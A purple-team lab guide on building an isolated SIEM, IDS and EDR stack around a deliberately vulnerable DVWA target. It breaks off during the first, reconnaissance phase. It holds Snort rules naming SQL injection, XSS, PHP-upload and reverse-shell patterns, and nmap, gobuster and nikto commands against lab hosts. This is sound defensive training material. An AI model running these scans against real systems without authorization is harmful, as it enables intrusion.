# Operation Dual Shield — Complete Project Guide

> **Purple Team Cybersecurity Lab Exercise**
> TryHackMe: SOC Level 1 + Jr Penetration Tester
> VMware Host-Only Lab · 192.168.248.0/24

---

## Table of Contents

- [1. Project Overview](#1-project-overview)
- [2. Lab Environment & Network](#2-lab-environment--network)
  - [2.1 Machine Inventory](#21-machine-inventory)
  - [2.2 VMware Network Configuration](#22-vmware-network-configuration)
  - [2.3 Enable Promiscuous Mode (The Watcher)](#23-enable-promiscuous-mode-the-watcher)
  - [2.4 Verify Connectivity](#24-verify-connectivity)
- [3. Target Setup — DVWA on Windows 10](#3-target-setup--dvwa-on-windows-10)
  - [3.1 Install XAMPP](#31-install-xampp)
  - [3.2 Start Apache and MySQL](#32-start-apache-and-mysql)
  - [3.3 Download and Extract DVWA](#33-download-and-extract-dvwa)
  - [3.4 Configure DVWA Database Credentials](#34-configure-dvwa-database-credentials)
  - [3.5 Initialize the DVWA Database](#35-initialize-the-dvwa-database)
  - [3.6 Log In and Set Security Level](#36-log-in-and-set-security-level)
  - [3.7 Verify DVWA is Reachable from Kali 1](#37-verify-dvwa-is-reachable-from-kali-1)
- [4. SIEM Setup — Elastic Stack on Kali 2](#4-siem-setup--elastic-stack-on-kali-2)
  - [4.1 Update System and Install Java](#41-update-system-and-install-java)
  - [4.2 Add Elastic APT Repository](#42-add-elastic-apt-repository)
  - [4.3 Install and Configure Elasticsearch](#43-install-and-configure-elasticsearch)
  - [4.4 Install and Configure Kibana](#44-install-and-configure-kibana)
  - [4.5 Create Service Account Token and Start Kibana](#45-create-service-account-token-and-start-kibana)
- [5. IDS Setup — Snort 3 on Kali 2](#5-ids-setup--snort-3-on-kali-2)
  - [5.1 Install Snort 3](#51-install-snort-3)
  - [5.2 Configure snort.lua](#52-configure-snortlua)
  - [5.3 Write Custom Detection Rules](#53-write-custom-detection-rules)
  - [5.4 Validate Configuration](#54-validate-configuration)
  - [5.5 Run Snort 3 in Detection Mode](#55-run-snort-3-in-detection-mode)
- [6. EDR Setup — Wazuh Manager + Agent](#6-edr-setup--wazuh-manager--agent)
  - [6.1 Install Wazuh Manager on Kali 2](#61-install-wazuh-manager-on-kali-2)
  - [6.2 Configure ossec.conf Remote Section](#62-configure-ossecconf-remote-section)
  - [6.3 Register Windows Agent](#63-register-windows-agent)
  - [6.4 Install Wazuh Agent on Windows 10](#64-install-wazuh-agent-on-windows-10)
  - [6.5 Import Agent Key and Start Service](#65-import-agent-key-and-start-service)
  - [6.6 Verify Agent Connection on Kali 2](#66-verify-agent-connection-on-kali-2)
  - [6.7 Install Filebeat and Connect Wazuh to Elasticsearch](#67-install-filebeat-and-connect-wazuh-to-elasticsearch)
  - [6.8 Verify Events Appear in Kibana](#68-verify-events-appear-in-kibana)
- [7. Snort 3 + Wazuh Integration](#7-snort-3--wazuh-integration)
  - [7.1 Add Custom Decoder](#71-add-custom-decoder)
  - [7.2 Add Wazuh Local Rules](#72-add-wazuh-local-rules)
  - [7.3 Verify Snort Alerts in Wazuh](#73-verify-snort-alerts-in-wazuh)
  - [7.4 SOAR Setup — Wazuh Active Response (Auto-Block)](#74-soar-setup--wazuh-active-response-auto-block)
  - [7.5 Test Active Response](#75-test-active-response)
  - [7.6 Verify Auto-Unblock](#76-verify-auto-unblock)
- [8. Phase 1 — Reconnaissance and Scanning](#8-phase-1--reconnaissance-and-scanning)
  - [8.1 Host Discovery (Nmap Ping Scan)](#81-host-discovery-nmap-ping-scan)
  - [8.2 Full Port Scan](#82-full-port-scan)
  - [8.3 Service Version Detection](#83-service-version-detection)
  - [8.4 Aggressive Scan with Output](#84-aggressive-scan-with-output)
  - [8.5 Directory Enumeration (Gobuster)](#85-directory-enumeration-gobuster)
  - [8.6 Web Vulnerability Scan (Nikto)](#86-web-vulnerability-scan-nikto)
  - [8.7 Detection Check — Snort, Wazuh, and Kibana](#87-detection-check--snort-wazuh-and-kibana)
  - [8.8 Write SOC Triage Report — Phase 1](#88-write-soc-triage-report--phase-1)
- [9. Phase 2 — Web Application Exploitation](#9-phase-2--web-application-exploitation)
  - [9.1 Configure Burp Suite Proxy](#91-configure-burp-suite-proxy)
  - [9.2 SQL Injection — Manual Testing](#92-sql-injection--manual-testing)
  - [9.3 SQL Injection — Automated with sqlmap](#93-sql-injection--automated-with-sqlmap)
  - [9.4 Stored XSS Attack](#94-stored-xss-attack)
  - [9.5 Malicious File Upload — Web Shell](#95-malicious-file-upload--web-shell)
  - [9.6 Remote Command Execution via Web Shell](#96-remote-command-execution-via-web-shell)
  - [9.7 Detection Check — Snort, Apache Logs, Kibana](#97-detection-check--snort-apache-logs-kibana)
  - [9.8 Write SOC Triage Report — Phase 2](#98-write-soc-triage-report--phase-2)
- [10. Phase 3 — Post-Exploitation](#10-phase-3--post-exploitation)
  - [10.1 Generate Meterpreter Payload](#101-generate-meterpreter-payload)
  - [10.2 Set Up Metasploit Listener](#102-set-up-metasploit-listener)
  - [10.3 Host Payload on Python HTTP Server](#103-host-payload-on-python-http-server)
  - [10.4 Download Payload to Windows via Web Shell](#104-download-payload-to-windows-via-web-shell)
  - [10.5 Execute Payload via Web Shell](#105-execute-payload-via-web-shell)
  - [10.6 Meterpreter Post-Exploitation Commands](#106-meterpreter-post-exploitation-commands)
  - [10.7 Privilege Escalation to SYSTEM](#107-privilege-escalation-to-system)
  - [10.8 Credential Dumping (hashdump)](#108-credential-dumping-hashdump)
  - [10.9 Screenshot and Persistence via Scheduled Task](#109-screenshot-and-persistence-via-scheduled-task)
  - [10.10 Detection Check — Wazuh, Kibana, Snort](#1010-detection-check--wazuh-kibana-snort)
  - [10.11 Write SOC Triage Report — Phase 3](#1011-write-soc-triage-report--phase-3)
- [11. Phase 4 — Persistence, Evasion, and C2](#11-phase-4--persistence-evasion-and-c2)
  - [11.1 Registry-Based Persistence](#111-registry-based-persistence)
  - [11.2 Hidden Administrator Account](#112-hidden-administrator-account)
  - [11.3 Event Log Clearing (Defense Evasion)](#113-event-log-clearing-defense-evasion)
  - [11.4 C2 Beaconing Simulation](#114-c2-beaconing-simulation)
  - [11.5 Detection Check — Event IDs 1102, 4720, 4732, 13](#115-detection-check--event-ids-1102-4720-4732-13)
- [12. SOC Documentation and Incident Response](#12-soc-documentation-and-incident-response)
  - [12.1 Create Evidence Folder](#121-create-evidence-folder)
  - [12.2 Master Attack Timeline](#122-master-attack-timeline)
  - [12.3 Final Incident Response Report](#123-final-incident-response-report)
  - [12.4 MITRE ATT&CK Mapping](#124-mitre-attck-mapping)
- [13. Troubleshooting](#13-troubleshooting)
- [14. Quick Reference — Service Startup Commands](#14-quick-reference--service-startup-commands)
- [15. Evidence Files Summary](#15-evidence-files-summary)
- [16. Project Completion Checklist](#16-project-completion-checklist)

---

## 1. Project Overview

Operation Dual Shield is a **Purple Team** cybersecurity lab exercise. You play both the attacker (Red Team) and the defender (Blue Team) in a controlled virtual environment. The project integrates tools and methodologies from TryHackMe's **SOC Level 1** and **Jr Penetration Tester** learning paths.

The attack progresses through four phases — reconnaissance, web exploitation, post-exploitation, and persistence — while the defensive stack (Snort 3 IDS, Wazuh EDR, Elastic SIEM) detects every action in real time. A lightweight SOAR layer (Wazuh Active Response) automatically blocks attacker IPs on the SOC infrastructure when Snort alerts fire, closing the loop from detection to response. Final result: **19/19 techniques detected — 100% detection rate**.

**Architecture Overview:**

```
Kali 1 (Attacker)                    Windows Target
192.168.248.129                       192.168.248.128
      |                                     |
      |  1. Create registry persistence --->|
      |  2. Create new admin user ---------->|
      |  3. Clear Windows event logs ------->|
      |  4. Simulate C2 beacon ----------->|
      |                                     V
      |                            Kali 2 (Defender)
      |                            192.168.248.130
      |                            ┌──────────────────────┐
      |                            │ Snort 3 IDS          │
      |                            │   ↓ detects          │
      |                            │ Wazuh EDR            │
      |                            │   ↓ correlates       │
      |                            │ Elastic SIEM/Kibana  │
      |                            │   ↓ visualizes       │
      |                            │ SOAR (Active Response)│
      |                            │   ↓ auto-blocks      │
      |<--- iptables DROP ---------|   attacker IP        │
      |    (5 min timeout)         └──────────────────────┘
      V
  Document all actions
  for IR report
```

---

## 2. Lab Environment & Network

### 2.1 Machine Inventory

| Machine | IP Address | OS | Role |
|---|---|---|---|
| Kali Linux 1 | 192.168.248.129 | Kali Linux | Red Team / Attacker |
| Windows 10 | 192.168.248.128 | Windows 10 | Target: DVWA + XAMPP + Wazuh Agent |
| Kali Linux 2 | 192.168.248.130 | Kali Linux | Blue Team: Elastic SIEM + Kibana + Snort 3 + Wazuh Manager + SOAR (Active Response) |

### 2.2 VMware Network Configuration

All three VMs must be on the same Host-Only network segment for isolation.

1. Open VMware Workstation
2. Click **Edit -> Virtual Network Editor**
3. Select **VMnet1** — confirm Type shows **Host-only**
4. Note the Subnet IP: `192.168.248.0` with mask `255.255.255.0`
5. Click **OK**
6. For **each VM** (Kali 1, Windows 10, Kali 2):
   - Right-click VM -> **Settings**
   - Click **Network Adapter**
   - Select **Host-only**
   - Click **OK**

### 2.3 Enable Promiscuous Mode (The Watcher)

Because VMware acts like a smart switch, it normally hides traffic that isn't addressed to your specific VM. To allow Snort 3 to see all network traffic, enable promiscuous mode:

1. Unlock the Virtual Network Editor with **Admin privileges**
2. Modify the **Kali 2 .vmx** configuration file to add:
   ```
   ethernet0.noPromisc = "FALSE"
   ethernet1.noPromisc = "FALSE"
   ```
3. Alternatively, use the Linux command to manually force the interface:
   ```bash
   sudo ip link set eth1 promisc on
   ```

### 2.4 Verify Connectivity

From Kali 1, open a terminal:

```bash
# Check your own IP
ip a

# Ping the Windows target
ping -c 4 192.168.248.128

# Ping the SIEM machine
ping -c 4 192.168.248.130
```

> **Note:** Windows Firewall blocks ICMP by default. If ping to Windows fails but TCP connections on port 80 work later, the network is fine.

> **Fix — VM has no IP:**
> ```bash
> sudo dhclient eth0
> # or sudo dhclient ens33 (depending on your interface name)
> ```

---

## 3. Target Setup — DVWA on Windows 10

All steps in this section are performed **inside the Windows 10 VM**.

### 3.1 Install XAMPP

1. Open a browser inside Windows 10
2. Go to: `https://www.apachefriends.org/download.html`
3. Download XAMPP for **PHP 8.2**
4. Run the installer — click Next on every screen
5. Components to select: **Apache, MySQL, PHP, phpMyAdmin** (uncheck everything else)
6. Install path: leave as `C:\xampp` (do NOT change)
7. When finished, the XAMPP Control Panel opens

### 3.2 Start Apache and MySQL

In the XAMPP Control Panel:

1. Click **Start** next to **Apache** — wait for green status (ports 80, 443)
2. Click **Start** next to **MySQL** — wait for green status (port 3306)

> **Verify:** Open browser -> go to `http://localhost` -> you should see the XAMPP dashboard.

### 3.3 Download and Extract DVWA

1. In browser: go to `https://github.com/digininja/DVWA/archive/refs/heads/master.zip`
2. The file `DVWA-master.zip` downloads automatically
3. Right-click the zip -> **Extract All** -> change destination to `C:\xampp\htdocs\`
4. Click **Extract**
5. Verify: `C:\xampp\htdocs\DVWA-master` folder exists

### 3.4 Configure DVWA Database Credentials

1. Navigate to `C:\xampp\htdocs\DVWA-master\config\`
2. Copy `config.inc.php.dist` -> paste -> rename the copy to `config.inc.php`
3. Right-click `config.inc.php` -> **Open with** -> **Notepad**
4. Find and change the `db_user` line:

```php
// CHANGE FROM:
$_DVWA[ 'db_user' ] = getenv('DB_USER') ?: 'dvwa';

// CHANGE TO:
$_DVWA[ 'db_user' ] = getenv('DB_USER') ?: 'root';

// ALSO ENSURE password is empty:
$_DVWA[ 'db_password' ] = getenv('DB_PASSWORD') ?: '';
```

5. Press **Ctrl+S** to save, close Notepad

> **WARNING:** If you leave `db_user` as `'dvwa'`, setup will fail with: `Access denied for user 'dvwa'@'localhost'`. XAMPP only creates a `root` user with no password.

### 3.5 Initialize the DVWA Database

1. Open browser -> go to `http://localhost/DVWA-master/setup.php`
2. Scroll to bottom -> click **Create / Reset Database**
3. Wait for: *"Setup successful! Database has been created."*
4. Page redirects to the DVWA login screen

### 3.6 Log In and Set Security Level

1. Login with: **Username:** `admin` / **Password:** `password`
2. In left menu, click **DVWA Security**
3. Set Security Level dropdown to **Low**
4. Click **Submit**

### 3.7 Verify DVWA is Reachable from Kali 1

From Kali 1 terminal:

```bash
curl http://192.168.248.128/DVWA-master/login.php
```

> **Expected:** A wall of HTML code appears — confirms Kali can reach DVWA.

---

## 4. SIEM Setup — Elastic Stack on Kali 2

All steps in this section are performed **on Kali 2 (192.168.248.130)**.

### 4.1 Update System and Install Java

```bash
sudo apt update && sudo apt upgrade -y
sudo apt install default-jdk -y
java -version
# Expected: openjdk version "17.x.x" ...
```

### 4.2 Add Elastic APT Repository

```bash
# Import GPG key
wget -qO - https://artifacts.elastic.co/GPG-KEY-elasticsearch | \
  sudo gpg --dearmor -o /usr/share/keyrings/elasticsearch-keyring.gpg

# Add repository
echo "deb [signed-by=/usr/share/keyrings/elasticsearch-keyring.gpg] \
  https://artifacts.elastic.co/packages/8.x/apt stable main" | \
  sudo tee /etc/apt/sources.list.d/elastic-8.x.list

# Update package list
sudo apt update
```

### 4.3 Install and Configure Elasticsearch

```bash
sudo apt install elasticsearch -y
```

> **CRITICAL:** When installation completes, Elasticsearch prints an auto-generated password for the `elastic` user. **COPY AND SAVE THIS PASSWORD IMMEDIATELY.** If you miss it:
> ```bash
> sudo /usr/share/elasticsearch/bin/elasticsearch-reset-password -u elastic
> ```

Edit the configuration file:

```bash
sudo nano /etc/elasticsearch/elasticsearch.yml
```

Use this complete configuration:

```yaml
cluster.name: "kali-cluster"
node.name: "kali-node"

path.data: /var/lib/elasticsearch
path.logs: /var/log/elasticsearch

network.host: 127.0.0.1
http.port: 9200

discovery.type: single-node

xpack.security.enabled: true
xpack.security.enrollment.enabled: true

xpack.security.http.ssl:
  enabled: true
  keystore.path: certs/http.p12

xpack.security.transport.ssl:
  enabled: true
  verification_mode: certificate
  keystore.path: certs/elastic-certificates.p12
  truststore.path: certs/elastic-certificates.p12
```

Save: `Ctrl+X -> Y -> Enter`

Start and enable:

```bash
sudo systemctl start elasticsearch
sudo systemctl enable elasticsearch
sudo systemctl status elasticsearch
# Look for: Active: active (running)
```

### 4.4 Install and Configure Kibana

```bash
sudo apt install kibana -y
```

Copy the CA certificate to Kibana:

```bash
sudo cp /tmp/http-ssl/kibana/elasticsearch-ca.pem /etc/kibana/elasticsearch-ca.pem
```

Edit Kibana configuration:

```bash
sudo nano /etc/kibana/kibana.yml
```

Use this complete configuration:

```yaml
server.port: 5601
server.host: "127.0.0.1"
elasticsearch.hosts: ["https://127.0.0.1:9200"]
elasticsearch.serviceAccountToken: "AAEAAWVsYXN0aWMva2liYW5hL2tpYmFuYV90b2tlbjp0QXF3YmtPUlNDS2tIc2pYdXBKUjdB"
elasticsearch.ssl.certificateAuthorities: ["/etc/kibana/elasticsearch-ca.pem"]
elasticsearch.ssl.verificationMode: none
pid.file: /run/kibana/kibana.pid
logging:
  appenders:
    file:
      type: file
      fileName: /var/log/kibana/kibana.log
      layout:
        type: json
  root:
    appenders:
      - default
      - file
```

> **Note:** The `serviceAccountToken` shown above is an example. Generate your own token as shown in Section 4.5.

Save and start:

```bash
sudo systemctl start kibana
sudo systemctl enable kibana
```

### 4.5 Create Service Account Token and Start Kibana

Instead of using enrollment tokens (which expire in 30 minutes), create a persistent service account token:

```bash
# Generate a Kibana service account token
sudo curl -X POST -u elastic:YOUR_ELASTIC_PASSWORD \
  https://localhost:9200/_security/service/elastic/kibana/credential/token/kibana_token \
  -k -H "Content-Type: application/json"
```

1. Copy the token value from the response
2. Paste it into `/etc/kibana/kibana.yml` as the `elasticsearch.serviceAccountToken` value
3. Restart Kibana:
   ```bash
   sudo systemctl restart kibana
   ```
4. Open Firefox on Kali 2 -> go to `http://127.0.0.1:5601`
5. Log in: **Username:** `elastic` / **Password:** [your saved password]

> **Expected:** Kibana dashboard loads — dark-themed interface with left menu.

---

## 5. IDS Setup — Snort 3 on Kali 2

### 5.1 Install Snort 3

```bash
sudo apt update
sudo apt install snort -y
# When prompted for network address, enter: 192.168.248.0/24

snort --version
# Expected: Snort! Version 3.12.1.0
```

### 5.2 Configure snort.lua

```bash
sudo nano /etc/snort/snort.lua
```

Set the network variables and IPS section:

```lua
HOME_NET = '192.168.248.0/24'
EXTERNAL_NET = '!$HOME_NET'

ips =
{
    enable_builtin_rules = true,
    include = '/etc/snort/local.rules',
    variables = default_variables
}

alert_fast =
{
    file = true
}
```

Save: `Ctrl+X -> Y -> Enter`

### 5.3 Write Custom Detection Rules

```bash
sudo nano /etc/snort/local.rules
```

Add all 7 rules:

```
# SID 1000001: Nmap SYN scan (20+ SYN packets in 2 seconds)
alert tcp any any -> $HOME_NET any (msg:"NMAP SYN Scan Detected"; flags:S; detection_filter: track by_src, count 20, seconds 2; sid:1000001; rev:1;)

# SID 1000002: ICMP ping sweep (5+ ICMP echo in 2 seconds)
alert icmp any any -> $HOME_NET any (msg:"ICMP Ping Sweep Detected"; itype:8; detection_filter: track by_src, count 5, seconds 2; sid:1000002; rev:1;)

# SID 1000003: SQL Injection (SELECT...FROM)
alert tcp any any -> $HOME_NET 80 (msg:"SQL Injection Attempt Detected"; content:"SELECT"; nocase; content:"FROM"; nocase; sid:1000003; rev:1;)

# SID 1000004: UNION SELECT injection
alert tcp any any -> $HOME_NET 80 (msg:"SQL Injection UNION SELECT Detected"; content:"UNION"; nocase; content:"SELECT"; nocase; sid:1000004; rev:1;)

# SID 1000005: XSS script tag
alert tcp any any -> $HOME_NET 80 (msg:"XSS Attempt Detected - Script Tag"; content:"<script>"; nocase; sid:1000005; rev:1;)

# SID 1000006: PHP file upload
alert tcp any any -> $HOME_NET 80 (msg:"Suspicious PHP File Upload Attempt"; content:".php"; nocase; content:"filename="; nocase; sid:1000006; rev:1;)

# SID 1000007: Outbound reverse shell
alert tcp $HOME_NET any -> any any (msg:"Possible Reverse Shell Connection Outbound"; content:"cmd.exe"; nocase; sid:1000007; rev:1;)
```

Save and exit.

### 5.4 Validate Configuration

```bash
sudo snort -c /etc/snort/snort.lua -T
# Expected: "Snort successfully validated the configuration!"
```

### 5.5 Run Snort 3 in Detection Mode

```bash
# Find your interface name
ip a
# Note the interface next to 192.168.248.130 (usually eth0 or ens33)

# Run Snort 3 with logging (replace eth0 with your interface)
sudo snort -c /etc/snort/snort.lua -i eth0 -A alert_fast -l /var/log/snort

# Or run as a daemon (background) for production use:
sudo snort -c /etc/snort/snort.lua -i eth0 -A alert_fast -l /var/log/snort -D
```

> **IMPORTANT:** Always start Snort 3 on Kali 2 **BEFORE** starting any attack phase on Kali 1. Snort only detects live traffic.

> **Monitor alerts in real-time:**
> ```bash
> sudo tail -f /var/log/snort/alert_fast.txt
> ```

---

## 6. EDR Setup — Wazuh Manager + Agent

### 6.1 Install Wazuh Manager on Kali 2

```bash
sudo apt install curl apt-transport-https unzip wget -y

# Add Wazuh GPG key
curl -s https://packages.wazuh.com/key/GPG-KEY-WAZUH | \
  sudo gpg --dearmor -o /usr/share/keyrings/wazuh.gpg

# Add Wazuh repository
echo "deb [signed-by=/usr/share/keyrings/wazuh.gpg] \
  https://packages.wazuh.com/4.x/apt/ stable main" | \
  sudo tee /etc/apt/sources.list.d/wazuh.list

sudo apt update
sudo apt install wazuh-manager -y
sudo systemctl start wazuh-manager
sudo systemctl enable wazuh-manager
```

### 6.2 Configure ossec.conf Remote Section

```bash
sudo nano /var/ossec/etc/ossec.conf
```

Find the `<remote>` block and ensure:

```xml
<remote>
  <connection>secure</connection>
  <port>1514</port>
  <protocol>tcp</protocol>
  <allowed-ips>192.168.248.0/24</allowed-ips>
</remote>
```

```bash
sudo systemctl restart wazuh-manager
```

### 6.3 Register Windows Agent

```bash
sudo /var/ossec/bin/manage_agents
# Type A -> Enter (add agent)
# Agent name: Windows10-Target
# Agent IP: 192.168.248.128
# Confirm: y
# Type E -> Enter (extract key)
# Agent ID: 001
# COPY THE ENTIRE KEY STRING — save it for Windows
# Type Q -> quit
```

### 6.4 Install Wazuh Agent on Windows 10

Switch to **Windows 10 VM**:

1. Open browser -> download `https://packages.wazuh.com/4.x/windows/wazuh-agent-4.7.3-1.msi`
2. Double-click the MSI installer
3. When prompted for Manager IP, enter: `192.168.248.130`
4. Complete installation

### 6.5 Import Agent Key and Start Service

1. Open **Wazuh Agent Manager** (search in Start menu)
2. Click **Manage** tab -> **Import key**
3. Paste the key string from step 6.3
4. Click **OK -> Save -> Start**
5. Go to Windows Services (`services.msc`) -> find Wazuh -> set Startup type to **Automatic**

### 6.6 Verify Agent Connection on Kali 2

```bash
sudo /var/ossec/bin/agent_control -l
# Expected:
# ID: 001, Name: Windows10-Target, IP: 192.168.248.128, Active
```

> **Fix — Agent shows "Disconnected":**
> ```bash
> sudo ufw allow 1514/tcp
> sudo ufw allow 1515/tcp
> ```
> Then restart the Windows Wazuh service.

### 6.7 Install Filebeat and Connect Wazuh to Elasticsearch

```bash
sudo apt install filebeat -y

# Download Wazuh Filebeat config
sudo curl -so /etc/filebeat/filebeat.yml \
  https://packages.wazuh.com/4.7/tpl/wazuh/filebeat/filebeat.yml

# Edit config — add your Elastic password
sudo nano /etc/filebeat/filebeat.yml
```

Find and fill in:

```yaml
output.elasticsearch:
  hosts: ['https://127.0.0.1:9200']
  username: 'elastic'
  password: 'YOUR_ELASTIC_PASSWORD_HERE'
  ssl.verification_mode: none
```

```bash
sudo systemctl start filebeat
sudo systemctl enable filebeat
```

### 6.8 Verify Events Appear in Kibana

1. Go to `http://127.0.0.1:5601` -> log in
2. Click **menu -> Discover**
3. Create data view with index pattern: `wazuh-alerts-*`

> **Expected:** Live events from Windows appear — login events, process starts, system activity.

---

## 7. Snort 3 + Wazuh Integration

To view Snort 3 alerts inside Wazuh and Kibana, add a custom decoder and local rules.

### 7.1 Add Custom Decoder

```bash
sudo nano /var/ossec/etc/decoders/local_decoder.xml
```

Add:

```xml
<decoder name="snort3-fast">
  <prematch>] [Priority: </prematch>
</decoder>

<decoder name="snort3-fast-fields">
  <parent>snort3-fast</parent>
  <regex type="pcre2">] \[(\d+:\d+:\d+)\] "([^"]+)" \[.+\[Priority: (\d+)\] \{(\w+)\} ([\d.]+):(\d+) -> ([\d.]+):(\d+)</regex>
  <order>id, msg, priority, proto, srcip, srcport, dstip, dstport</order>
</decoder>
```

Save and restart Wazuh manager:

```bash
sudo systemctl restart wazuh-manager
```

### 7.2 Add Wazuh Local Rules

```bash
sudo nano /var/ossec/etc/rules/local_rules.xml
```

Add:

```xml
<group name="snort3,ids,">

  <rule id="100200" level="6">
    <decoded_as>snort3-fast</decoded_as>
    <description>Snort IDS alert: $(msg)</description>
    <group>snort_alert,</group>
  </rule>

  <rule id="100201" level="10">
    <if_sid>100200</if_sid>
    <match>NMAP SYN Scan</match>
    <description>Snort: Nmap SYN Scan detected from $(srcip)</description>
    <group>recon,port_scan,</group>
  </rule>

  <rule id="100202" level="10">
    <if_sid>100200</if_sid>
    <match>ICMP Ping Sweep</match>
    <description>Snort: ICMP Ping Sweep detected from $(srcip)</description>
    <group>recon,</group>
  </rule>

  <rule id="100203" level="12">
    <if_sid>100200</if_sid>
    <match>SQL Injection</match>
    <description>Snort: SQL Injection attempt detected from $(srcip)</description>
    <group>web_attack,sql_injection,</group>
  </rule>

  <rule id="100204" level="12">
    <if_sid>100200</if_sid>
    <match>XSS</match>
    <description>Snort: XSS attempt detected from $(srcip)</description>
    <group>web_attack,xss,</group>
  </rule>

  <rule id="100205" level="12">
    <if_sid>100200</if_sid>
    <match>PHP File Upload</match>
    <description>Snort: Suspicious PHP upload detected from $(srcip)</description>
    <group>web_attack,</group>
  </rule>

  <rule id="100206" level="14">
    <if_sid>100200</if_sid>
    <match>Reverse Shell</match>
    <description>Snort: Possible reverse shell detected from $(srcip)</description>
    <group>attack,</group>
  </rule>

</group>
```

Save and restart Wazuh manager:

```bash
sudo systemctl restart wazuh-manager
```

### 7.3 Verify Snort Alerts in Wazuh

After running an attack phase, check that Snort alerts appear in Wazuh:

```bash
sudo cat /var/ossec/logs/alerts/alerts.json | grep snort3
```

In Kibana Discover, search:

```
# Search 1 — find any Snort alerts
rule.groups: snort3

# Search 2 — find alerts from attacker IP
data.srcip: "192.168.248.129"

# Search 3 — find web attack alerts
rule.description: *SQL*

# Search 4 — find by rule ID
rule.id: "100203"
```

### 7.4 SOAR Setup — Wazuh Active Response (Auto-Block)

Wazuh includes a built-in SOAR capability called **Active Response**. When a Snort 3 alert fires and Wazuh processes it, Active Response can automatically run an iptables command to **block the attacker's IP** on Kali 2. This protects the SOC infrastructure without needing any extra software.

**How the chain works:**

```
Attacker scans/attacks target (.128)
    ↓
Snort 3 detects (promiscuous mode on Kali 2)
    ↓
Wazuh rule fires (snort3 group)
    ↓
Active Response triggers firewall-drop
    ↓
iptables -I INPUT -s <attacker_ip> -j DROP (on Kali 2)
    ↓
Attacker is blocked from reaching SOC infrastructure
    ↓
Auto-unblocked after 5 minutes (safe timeout)
```

**Step 1 — Verify the built-in script exists:**

```bash
ls /var/ossec/active-response/bin/firewall-drop
# Expected: /var/ossec/active-response/bin/firewall-drop
```

**Step 2 — Configure ossec.conf:**

```bash
sudo nano /var/ossec/etc/ossec.conf
```

Add these two blocks **inside** the `<ossec_config>` tag, just before the closing `</ossec_config>`:

```xml
<!-- SOAR: Define the firewall-drop command -->
<command>
  <name>firewall-drop</name>
  <executable>firewall-drop</executable>
  <timeout_allowed>yes</timeout_allowed>
</command>

<!-- SOAR: Trigger auto-block on any Snort 3 alert -->
<active-response>
  <command>firewall-drop</command>
  <location>local</location>
  <rules_group>snort3,</rules_group>
  <timeout>300</timeout>
</active-response>
```

Configuration breakdown:

| Setting | Value | Meaning |
|---|---|---|
| `executable` | `firewall-drop` | Uses the built-in Wazuh iptables script |
| `location` | `local` | Runs on Kali 2 (manager) only — never touches Windows |
| `rules_group` | `snort3,` | Triggers on every rule in the snort3 group (rules 100200–100206) |
| `timeout` | `300` | Auto-removes the iptables block after 5 minutes |

> **Note on location:** The `local` setting means the block only applies to Kali 2 (the SOC/defender machine). This is intentional — blocking on the Windows target would require `location: all` and a working `firewall-drop` script on the Windows agent, which depends on the agent's Python environment. The `local` approach is reliable and protects the monitoring infrastructure.

**Step 3 — Verify iptables is available:**

```bash
which iptables
# Expected: /usr/sbin/iptables

sudo iptables -L INPUT -n --line-numbers
# Should show current INPUT chain rules (may be empty)
```

**Step 4 — Restart Wazuh Manager:**

```bash
sudo systemctl restart wazuh-manager
sudo systemctl status wazuh-manager
# Look for: Active: active (running)

# Check for config errors
sudo tail -20 /var/ossec/logs/ossec.log | grep -i "error\|active"
```

### 7.5 Test Active Response

Open **two terminals** on Kali 2:

**Terminal 1 — Watch active response log:**

```bash
sudo tail -f /var/ossec/logs/active-responses.log
```

**Terminal 2 — Watch iptables for new DROP rules:**

```bash
watch -n 2 'sudo iptables -L INPUT -n --line-numbers'
```

Now on **Kali 1**, trigger a Snort 3 detection:

```bash
sudo nmap -sS 192.168.248.128
```

**Expected result within seconds:**

Terminal 1 (active-responses.log):
```
/var/ossec/active-response/bin/firewall-drop add - 192.168.248.129 ...
```

Terminal 2 (iptables):
```
Chain INPUT (policy ACCEPT)
num  target     prot opt source               destination
1    DROP       all  --  192.168.248.129      0.0.0.0/0
```

**Verify block from Kali 1** (while block is active):

```bash
ping -c 4 192.168.248.130
# Expected: 100% packet loss — Kali 2 is unreachable (attacker is blocked)
```

### 7.6 Verify Auto-Unblock

After the 5-minute timeout (300 seconds), Wazuh automatically removes the iptables rule.

**On Kali 2 — Terminal 1 (active-responses.log):**

```
/var/ossec/active-response/bin/firewall-drop delete - 192.168.248.129 ...
```

**On Kali 2 — Terminal 2 (iptables):**

```
Chain INPUT (policy ACCEPT)
num  target     prot opt source               destination
# Empty — DROP rule is gone
```

**On Kali 1 — confirm connectivity is restored:**

```bash
ping -c 4 192.168.248.130
# Expected: 4 packets received — Kali 2 is reachable again
```

> **KEY FINDING:** The SOAR auto-block loop completes in under 5 seconds from the moment of detection. The attacker is automatically cut off from the SOC infrastructure, and access is restored after the safe timeout period. No manual intervention is required.

---

## 8. Phase 1 — Reconnaissance and Scanning

**Machine:** Kali 1 (192.168.248.129) — Attacker

> **Pre-check:** Ensure Snort 3 is running on Kali 2 before starting.

### 8.1 Host Discovery (Nmap Ping Scan)

```bash
nmap -sn 192.168.248.128
# Expected: Host is up, MAC Address: 00:0C:29:XX:XX:XX (VMware)
```

### 8.2 Full Port Scan

```bash
nmap -p- 192.168.248.128
# Takes 3-10 minutes
# Expected ports: 80, 135, 139, 443, 445, 3306, 3389
```

### 8.3 Service Version Detection

```bash
nmap -sV -sC 192.168.248.128
# -sV = version detection, -sC = default scripts
```

### 8.4 Aggressive Scan with Output

```bash
nmap -A -T4 192.168.248.128 -oN /home/kali/nmap_results.txt
# -A = OS detection + version + scripts + traceroute
# -T4 = fast speed
# -oN = save output to file
```

### 8.5 Directory Enumeration (Gobuster)

```bash
gobuster dir \
  -u http://192.168.248.128 \
  -w /usr/share/wordlists/dirb/common.txt \
  -o /home/kali/gobuster_results.txt
# Key findings: /DVWA-master (301), /phpmyadmin (301)
```

### 8.6 Web Vulnerability Scan (Nikto)

```bash
nikto -h http://192.168.248.128 -o /home/kali/nikto_results.txt
# Takes 2-5 minutes
# Reports: missing headers, phpMyAdmin exposed, outdated PHP
```

### 8.7 Detection Check — Snort, Wazuh, and Kibana

Switch to **Kali 2**:

```bash
# Check Snort alerts
sudo cat /var/log/snort/alert_fast.txt
# Expected: NMAP SYN Scan Detected, ICMP Ping Sweep Detected

# Check Wazuh alerts
sudo cat /var/ossec/logs/alerts/alerts.json | grep snort3
```

In Kibana Discover, search:

```
rule.groups: snort3
data.srcip: "192.168.248.129"
```

### 8.8 Write SOC Triage Report — Phase 1

```bash
mkdir -p /home/kali/DualShield_Evidence
